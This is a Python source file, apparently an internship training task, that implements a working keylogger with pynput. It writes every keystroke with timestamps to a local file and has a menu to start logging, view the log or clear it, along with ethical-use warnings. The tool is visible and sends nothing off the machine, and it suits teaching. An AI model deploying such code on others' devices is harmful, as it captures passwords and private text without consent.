"""
==============================================
  Simple Keylogger  Prodigy InfoTech Task 04
  Cyber Security Internship
==============================================
  ETHICAL USE ONLY
    This keylogger is built for educational
    purposes as part of a Cyber Security
    internship task. Only use on your own
    device or with full permission.
==============================================
"""

from pynput import keyboard
from datetime import datetime
import os


#  Configuration 
LOG_FILE = "keylog.txt"       # File where keystrokes will be saved
LOG_COUNT = 0                 # Counter for keystrokes logged


def get_timestamp():
    """Returns current date and time as a formatted string."""
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def write_to_file(text):
    """Appends text to the log file."""
    with open(LOG_FILE, "a") as f:
        f.write(text)


def on_press(key):
    """
    Called every time a key is pressed.
    Logs the key to the file.
    """
    global LOG_COUNT

    try:
        # Regular keys (letters, numbers, symbols)
        char = key.char
        log_entry = char

    except AttributeError:
        # Special keys (Space, Enter, Backspace, Shift etc.)
        if key == keyboard.Key.space:
            log_entry = " "
        elif key == keyboard.Key.enter:
            log_entry = "\n[ENTER]\n"
        elif key == keyboard.Key.backspace:
            log_entry = "[BACKSPACE]"
        elif key == keyboard.Key.tab:
            log_entry = "[TAB]"
        elif key == keyboard.Key.caps_lock:
            log_entry = "[CAPS_LOCK]"
        elif key == keyboard.Key.delete:
            log_entry = "[DELETE]"
        elif key == keyboard.Key.esc:
            log_entry = "[ESC]"
        else:
            log_entry = f"[{key.name.upper()}]"

    # Write to file
    write_to_file(log_entry)
    LOG_COUNT += 1

    # Print to console so user can see it's working
    print(f"  Key logged: {repr(log_entry)}", end="\r")


def on_release(key):
    """
    Called every time a key is released.
    Stops the keylogger when ESC is pressed.
    """
    if key == keyboard.Key.esc:
        print()
        print()
        print("=" * 50)
        print(f"  ⏹  Keylogger stopped!")
        print(f"  📊 Total keystrokes logged : {LOG_COUNT}")
        print(f"  📁 Log saved to            : {LOG_FILE}")
        print("=" * 50)

        # Write session end marker to file
        write_to_file(f"\n\n--- Session Ended: {get_timestamp()} ---\n")

        # Return False stops the listener
        return False


def start_keylogger():
    """Starts the keylogger and listens for keystrokes."""
    global LOG_COUNT
    LOG_COUNT = 0

    # Write session start marker to log file
    write_to_file(f"\n\n{'='*40}\n")
    write_to_file(f"Session Started: {get_timestamp()}\n")
    write_to_file(f"{'='*40}\n")

    print("=" * 50)
    print("     🔐 Simple Keylogger")
    print("     Prodigy InfoTech — Task 04")
    print("=" * 50)
    print()
    print(f"  ✅ Keylogger is now RUNNING!")
    print(f"  📁 Logging keystrokes to: {LOG_FILE}")
    print(f"  ⏹  Press ESC to stop the keylogger")
    print()
    print("-" * 50)

    # Start listening to keyboard
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()


def view_log():
    """Displays the contents of the log file."""
    if not os.path.exists(LOG_FILE):
        print("  ❌ No log file found yet! Run the keylogger first.")
        return

    print()
    print("=" * 50)
    print(f"  📋 Contents of {LOG_FILE}:")
    print("=" * 50)
    with open(LOG_FILE, "r") as f:
        content = f.read()
        if content.strip():
            print(content)
        else:
            print("  (Log file is empty)")
    print("=" * 50)


def clear_log():
    """Clears the log file."""
    if os.path.exists(LOG_FILE):
        open(LOG_FILE, "w").close()
        print("  ✅ Log file cleared!")
    else:
        print("  ❌ No log file found!")


def main():
    print("=" * 50)
    print("     🔐 Simple Keylogger Tool")
    print("     Prodigy InfoTech — Task 04")
    print("=" * 50)
    print()
    print("  ⚠️  ETHICAL USE ONLY")
    print("  Only use on your own device or with")
    print("  explicit permission from the user.")
    print()

    while True:
        print("-" * 50)
        print("  1 → Start Keylogger")
        print("  2 → View Log File")
        print("  3 → Clear Log File")
        print("  4 → Exit")
        print("-" * 50)
        print()

        choice = input("  Enter choice (1/2/3/4): ").strip()

        if choice == '1':
            print()
            start_keylogger()

        elif choice == '2':
            view_log()

        elif choice == '3':
            confirm = input("  Are you sure you want to clear the log? (Y/N): ").strip().upper()
            if confirm == 'Y':
                clear_log()

        elif choice == '4':
            print()
            print("  Goodbye! Stay ethical! 👋")
            break

        else:
            print("  ❌ Invalid choice! Please enter 1, 2, 3 or 4.")

        print()


if __name__ == "__main__":
    main()
